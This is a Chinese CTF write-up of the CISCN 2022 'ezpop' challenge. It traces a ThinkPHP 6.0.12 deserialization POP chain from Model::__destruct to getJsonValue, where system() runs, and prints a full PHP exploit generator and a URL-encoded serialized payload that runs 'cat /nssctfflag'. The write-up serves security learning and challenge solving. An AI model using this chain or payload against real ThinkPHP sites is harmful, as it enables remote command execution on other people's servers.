---
title: "[CISCN 2022 初赛] ezpop：ThinkPHP 6 反序列化 POP 链 __destruct → call_user_func → system 写 /nssctfflag"
date: 2026-12-22 10:25:00 +0800
categories: [CTF竞赛]
tags: [CTF, CISCN, PHP反序列化, POP链, ThinkPHP, __destruct, call_user_func, WP]
---

{% raw %}
CISCN 2022 初赛的 Web 题 ezpop，一道 ThinkPHP 6 的反序列化 POP 链题，2 张实操截图。入口在 Index.php 的 test 路由，直接反序列化 POST 参数 a。用 phpstorm 全局搜 __destruct，定位到 vendor/topthink/think-orm/src/Model.php 里的实现，顺着这条线分析调用链：Model 的 __destruct 会调用 save()，其中经过 call_user_func([static::class, $call], $this) 触发可控方法；再控制 $this->withAttr=['whoami'=>['system']]、$this->json=['whoami']，最终进入 getJsonValue() 里的 call_user_func 形成 system('whoami')。文章从 POC 构造讲到 EXP 构造，完整给出把 private $data 设成 ['whoami'=>['cat /nssctfflag']] 的序列化对象，URL 编码后通过 a 参数传入，命令执行 cat /nssctfflag 读出 flag NSSCTF{18073cf0-1f30-4e54-9af6-54d62e0dfb96}。附源码关键片段、魔术方法触发顺序和最终 payload。

## [CISCN 2022 初赛]ezpop
![image-20261221221846-6nqzzyx](https://toxic1-sudo.github.io/assets/posts/ciscn2022-ezpop-thinkphp-pop-chain/image-20261221221846-6nqzzyx.png)
```
┌──(root㉿kali)-[~/桌面]
└─# dirsearch -u http://node4.anna.nssnode.cn:21967/
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460

Output File: /root/桌面/reports/http_node4.anna.nssnode.cn_21967/__26-12-21_09-19-15.txt

Target: http://node4.anna.nssnode.cn:21967/

[09:19:15] Starting:
[09:19:23] 403 -  289B  - /.ht_wsr.txt
[09:19:23] 403 -  289B  - /.htaccess.bak1
[09:19:23] 403 -  289B  - /.htaccess.orig
[09:19:23] 403 -  289B  - /.htaccess.sample
[09:19:23] 403 -  289B  - /.htaccess.save
[09:19:23] 403 -  289B  - /.htaccess_extra
[09:19:23] 403 -  289B  - /.htaccess_orig
[09:19:23] 403 -  289B  - /.htaccess_sc
[09:19:23] 403 -  289B  - /.htaccessBAK
[09:19:23] 403 -  289B  - /.htaccessOLD2
[09:19:23] 403 -  289B  - /.htaccessOLD
[09:19:23] 403 -  289B  - /.htm
[09:19:23] 403 -  289B  - /.html
[09:19:23] 403 -  289B  - /.httr-oauth
[09:19:23] 403 -  289B  - /.htpasswd_test
[09:19:23] 403 -  289B  - /.htpasswds
[09:20:24] 200 -    1KB - /favicon.ico
[09:21:03] 200 -   24B  - /robots.txt
[09:21:05] 403 -  289B  - /server-status
[09:21:05] 403 -  289B  - /server-status/
[09:21:11] 301 -  340B  - /static  ->  http://node4.anna.nssnode.cn:21967/static/
[09:21:33] 200 -  813KB - /www.zip
```
目录扫描，就一个压缩包有用
`www.zip`源码泄露，是tp6.0.12LTS框架，可以找通杀，尝试自己代码审计
phpstorm打开源码文件夹`ctrl+shift+f`全局搜索`__destruct`，发现`vendor\topthink\think-orm\src\Model.php`存在以下实现
```
public function __destruct()
    {
        if ($this->lazySave) {
            $this->save();
        }
    }
```
然后跟进`save()`
```
public function save(array $data = [], string $sequence = null): bool
    {
        // 数据对象赋值
        $this->setAttrs($data);

        if ($this->isEmpty() || false === $this->trigger('BeforeWrite')) {
            return false;
        }

        $result = $this->exists ? $this->updateData() : $this->insertData($sequence);

        if (false === $result) {
            return false;
        }
```
`$this->isEmpty()`或者`false===$this->trigger('BeforeWrite')`就会返回false，需要让`$this->isEmpty()`为false，`$this->trigger('BeforeWrite')`为true才能进入下一段执行，先看后面的trigger，位于`\vendor\topthink\think-orm\src\model\concern\ModelEvent.php`
```
    protected function trigger(string $event): bool
    {
        if (!$this->withEvent) {
            return true;
        }

        $call = 'on' . Str::studly($event);

        try {
            if (method_exists(static::class, $call)) {
                $result = call_user_func([static::class, $call], $this);
            } elseif (is_object(self::$event) && method_exists(self::$event, 'trigger')) {
                $result = self::$event->trigger('model.' . static::class . '.' . $event, $this);
                $result = empty($result) ? true : end($result);
            } else {
                $result = true;
            }

            return false === $result ? false : true;
        } catch (ModelEventException $e) {
            return false;
        }
    }
```
让`$this->withEvent`为false就可以返回true，再跟进`isEmpty()`
```
    public function isEmpty(): bool
    {
        return empty($this->data);
    }
```
`empty()`中，参数是非空非零的值会返回false，这些变量也会被认为是空：
```
""
int(0)
float(0.0)
"0"
NULL
FALSE
array() //空数组
$var; //未初始化的变量
```
那就只需要让`$this->data`不为空就可以了。跳过了上面的if语句判断，来到
```
$result = $this->exists ? $this->updateData() : $this->insertData($sequence);
```
三元运算符，这里的意思是`$this->exists`为true就执行`$this->updateData()`，为false执行`$this->insertData($sequence)`，`$this->exists`是可控的，先跟进`updateData()`
```
    protected function updateData(): bool
    {
        // 事件回调
        if (false === $this->trigger('BeforeUpdate')) {
            return false;
        }

        $this->checkData();

        // 获取有更新的数据
        $data = $this->getChangedData();

        if (empty($data)) {
            // 关联更新
            if (!empty($this->relationWrite)) {
                $this->autoRelationUpdate();
            }

            return true;
        }

        if ($this->autoWriteTimestamp && $this->updateTime) {
            // 自动写入更新时间
            $data[$this->updateTime]       = $this->autoWriteTimestamp();
            $this->data[$this->updateTime] = $data[$this->updateTime];
        }

        // 检查允许字段
        $allowFields = $this->checkAllowFields();

        foreach ($this->relationWrite as $name => $val) {
            if (!is_array($val)) {
                continue;
            }

            foreach ($val as $key) {
                if (isset($data[$key])) {
                    unset($data[$key]);
                }
            }
        }

        // 模型更新
        $db = $this->db();

        $db->transaction(function () use ($data, $allowFields, $db) {
            $this->key = null;
            $where     = $this->getWhere();

            $result = $db->where($where)
                ->strict(false)
                ->cache(true)
                ->setOption('key', $this->key)
                ->field($allowFields)
                ->update($data);

            $this->checkResult($result);

            // 关联更新
            if (!empty($this->relationWrite)) {
                $this->autoRelationUpdate();
            }
        });

        // 更新回调
        $this->trigger('AfterUpdate');

        return true;
    }
```
跟刚才绕过`trigger`一样，第二个if要传入非空的data，就可以走到`$allowFields = $this->checkAllowFields();`，而data是`$this->getChangedData()`赋值得来，跟进
```
    public function getChangedData(): array
    {
        $data = $this->force ? $this->data : array_udiff_assoc($this->data, $this->origin, function ($a, $b) {
            if ((empty($a) || empty($b)) && $a !== $b) {
                return 1;
            }

            return is_object($a) || $a != $b ? 1 : 0;
        });

        // 只读字段不允许更新
        foreach ($this->readonly as $key => $field) {
            if (array_key_exists($field, $data)) {
                unset($data[$field]);
            }
        }

        return $data;
    }
```
`$this->force`为true则执行`$this->data`，force默认为false，会执行后面的`array_udiff_assoc()`，就是用下面的自定义函数来比较`$this->data`和`$this->origin`，而两者默认是null，过不了`&& $a !== $b`的判断，所以会进入`return is_object($a) || $a != $b ? 1 : 0;`，最终会返回0，会把这个0赋给`$data`，为非空值，成功进入了`$allowFields = $this->checkAllowFields();`，跟进
```
    protected function checkAllowFields(): array
    {
        // 检测字段
        if (empty($this->field)) {
            if (!empty($this->schema)) {
                $this->field = array_keys(array_merge($this->schema, $this->jsonType));
            } else {
                $query = $this->db();
...
    }
```
`$this->field`是空的，会执行下面的else分支也就是`$this->db()`，跟进
```
    public function db($scope = []): Query
    {
        /** @var Query $query */
        $query = self::$db->connect($this->connection)
            ->name($this->name . $this->suffix)
            ->pk($this->pk);

        if (!empty($this->table)) {
            $query->table($this->table . $this->suffix);
        }

...
    }
```
`$this->table`可控，能够进入到if里，由于用了`.`来拼接`$this->table`和`$this->suffix`，也就是把这两个变量当做字符串来处理，倘若传入对象，则会触发`__toString()`，因此现在可以寻找`__toString()`了，在`www/vendor/topthink/think-orm/src/model/concern/Conversion.php`里的`__toString()`调用了`toJson()`，跟进调用了`toArray()`
```
    public function toJson(int $options = JSON_UNESCAPED_UNICODE): string
    {
        return json_encode($this->toArray(), $options);
    }

    public function __toString()
    {
        return $this->toJson();
    }
```
```
    public function toArray(): array
    {
...
        // 合并关联数据
        $data = array_merge($this->data, $this->relation);

        foreach ($data as $key => $val) {
...
                // 关联模型对象
                if (!isset($this->hidden[$key]) || true !== $this->hidden[$key]) {
                    $item[$key] = $val->toArray();
                }
            } elseif (isset($this->visible[$key])) {
                $item[$key] = $this->getAttr($key);
            } elseif (!isset($this->hidden[$key]) && !$hasVisible) {
                $item[$key] = $this->getAttr($key);
            }
...
    }
```
` $data = array_merge($this->data, $this->relation);`这一句将两个数组合并，接下来遍历，中间用到`getAttr()`函数，跟进
```
    public function getAttr(string $name)
    {
        try {
            $relation = false;
            $value    = $this->getData($name);
        } catch (InvalidArgumentException $e) {
            $relation = $this->isRelationAttr($name);
            $value    = null;
        }

        return $this->getValue($name, $value, $relation);
    }
```
`$relation`默认是false的，`$value`从`getData()`获取，然后传到`getValue()`，跟进`getData()`看看
```
    public function getData(string $name = null)
    {
        if (is_null($name)) {
            return $this->data;
        }

        $fieldName = $this->getRealFieldName($name);

        if (array_key_exists($fieldName, $this->data)) {
            return $this->data[$fieldName];
        } elseif (array_key_exists($fieldName, $this->relation)) {
            return $this->relation[$fieldName];
        }

        throw new InvalidArgumentException('property not exists:' . static::class . '->' . $name);
    }
```
里面调用的`getRealFieldName`跟利用链关系不大，看`getValue()`
```
    protected function getValue(string $name, $value, $relation = false)
    {
        // 检测属性获取器
        $fieldName = $this->getRealFieldName($name);

        if (array_key_exists($fieldName, $this->get)) {
            return $this->get[$fieldName];
        }

        $method = 'get' . Str::studly($name) . 'Attr';
        if (isset($this->withAttr[$fieldName])) {
            if ($relation) {
                $value = $this->getRelationValue($relation);
            }

            if (in_array($fieldName, $this->json) && is_array($this->withAttr[$fieldName])) {
                $value = $this->getJsonValue($fieldName, $value);
...
    }
```
`$this->withAttr`存在于且为数组，`$fieldName`在`$this->json`中存在就能执行`getJsonValue`，跟进
```
    protected function getJsonValue($name, $value)
    {
        if (is_null($value)) {
            return $value;
        }

        foreach ($this->withAttr[$name] as $key => $closure) {
            if ($this->jsonAssoc) {
                $value[$key] = $closure($value[$key], $value);
            } else {
                $value->$key = $closure($value->$key, $value);
            }
        }

        return $value;
    }
```
变量覆盖RCE，控制`$this->jsonAssoc`为true即可利用
到这里整理一下链子
```
Conversion::__toString()
Conversion::toJson()
Conversion::toArray() //$this->data
Attribute::getAttr()
Attribute::getValue() //$this->json $this->withAttr
Attribute::getJsonValue()
```
data是可控的，如果控制data为`$this->data=['whoami'=>['whoami']]`，经过foreach传入`Attribute::getAttr()`，key就是whoami
```
    public function toArray(): array
    {
...
        // 合并关联数据
        $data = array_merge($this->data, $this->relation);
//$this->data=['whoami'=>['whoami']]
        foreach ($data as $key => $val) {
...
                // 关联模型对象
                if (!isset($this->hidden[$key]) || true !== $this->hidden[$key]) {
                    $item[$key] = $val->toArray();
                }
            } elseif (isset($this->visible[$key])) {
                $item[$key] = $this->getAttr($key);
            } elseif (!isset($this->hidden[$key]) && !$hasVisible) {
                $item[$key] = $this->getAttr($key);//$key=whoami
            }
...
    }
```
```
    public function getAttr(string $name)
    {
        try {
            $relation = false;
            $value    = $this->getData($name);
        } catch (InvalidArgumentException $e) {
            $relation = $this->isRelationAttr($name);
            $value    = null;
        }

        return $this->getValue($name, $value, $relation);
    }
```
`getAttr()`里用的是`getData()`来获取数组value的，刚才我们控制了data为键值对，`key`是`whoami`，值是`['whoami']`，最终`$value=['whoami']`，刚才说了`$this->withAttr`存在且为数组，`$fieldName`在`$this->json`中存在就能执行`getJsonValue`
```
        if (isset($this->withAttr[$fieldName])) {
            if ($relation) {
                $value = $this->getRelationValue($relation);
            }

            if (in_array($fieldName, $this->json) && is_array($this->withAttr[$fieldName])) {
                $value = $this->getJsonValue($fieldName, $value);
```
控制`$this->withAttr=['whoami'=>['system']]`，`$this->json=['whoami']`，进入最后的`getJsonValue()`：
```
    protected function getJsonValue($name, $value)
    {
        if (is_null($value)) {
            return $value;
        }

        foreach ($this->withAttr[$name] as $key => $closure) {
            if ($this->jsonAssoc) {
                $value[$key] = $closure($value[$key], $value);
            } else {
                $value->$key = $closure($value->$key, $value);
            }
        }

        return $value;
    }
```
`$name='whaomi,$value=['whoami'],$this->withAttr[$name]=['system']`
poc构造的角度结束，来看exp构造(`__destruct()`利用过程)
```
Model::__destruct()
Model::save()
Model::updateData()
Model::checkAllowFields()
Model::db()  //__toString()
```
```
    public function __destruct()
    {
        if ($this->lazySave) { //控制$this->lazySave=true
            $this->save();
        }
    }
```
```
        if ($this->isEmpty() || false === $this->trigger('BeforeWrite')) { //$this->data非空即可
            return false;
        }

        $result = $this->exists ? $this->updateData() : $this->insertData($sequence); //控制$this->exists为true
```
然后到`Model::db()`
```
    public function db($scope = []): Query
    {
        /** @var Query $query */
        $query = self::$db->connect($this->connection)
            ->name($this->name . $this->suffix)
            ->pk($this->pk);

        if (!empty($this->table)) {
            $query->table($this->table . $this->suffix);
        }//控制$this->talbe为实例化的对象当做字符串调用触发__toString()

...
    }
```
```
Model是抽象类，利用了我们涉及到的Attribute和Conversion接口，关键字可以直接使用
```
```
abstract class Model implements JsonSerializable, ArrayAccess, Arrayable, Jsonable
{
    use model\concern\Attribute;
    use model\concern\RelationShip;
    use model\concern\ModelEvent;
    use model\concern\TimeStamp;
    use model\concern\Conversion;
```
寻找一个可以被实例化的Model子类开始构造exp
```
<?php
    namespace think{
    abstract class Model{
        private $lazySave = true;
//        private $data = ['whoami'=>['ls /']];
        private $data = ['whoami'=>['cat /nssctfflag']];
        private $exists = true;
        protected $table;
        private $withAttr = ['whoami'=>['system']];
        protected $json = ['whoami'];
        protected $jsonAssoc = true;
    }
}
namespace think\model{
    use think\model;
    class Pivot extends Model{

    }
    $a = new Pivot(new Pivot());
    echo urlencode(serialize($a));
}
```
在题目的Index.php中存在一个test路由，里面反序列化了post参数a，传入即可
```

O%3A17%3A%22think%5Cmodel%5CPivot%22%3A7%3A%7Bs%3A21%3A%22%00think%5CModel%00lazySave%22%3Bb%3A1%3Bs%3A17%3A%22%00think%5CModel%00data%22%3Ba%3A1%3A%7Bs%3A6%3A%22whoami%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A15%3A%22cat+%2Fnssctfflag%22%3B%7D%7Ds%3A19%3A%22%00think%5CModel%00exists%22%3Bb%3A1%3Bs%3A8%3A%22%00%2A%00table%22%3BN%3Bs%3A21%3A%22%00think%5CModel%00withAttr%22%3Ba%3A1%3A%7Bs%3A6%3A%22whoami%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A6%3A%22system%22%3B%7D%7Ds%3A7%3A%22%00%2A%00json%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A6%3A%22whoami%22%3B%7Ds%3A12%3A%22%00%2A%00jsonAssoc%22%3Bb%3A1%3B%7D
```
![image-20261222102532-fqg1tz5](https://toxic1-sudo.github.io/assets/posts/ciscn2022-ezpop-thinkphp-pop-chain/image-20261222102532-fqg1tz5.png)
```
NSSCTF{18073cf0-1f30-4e54-9af6-54d62e0dfb96}
```
{% endraw %}
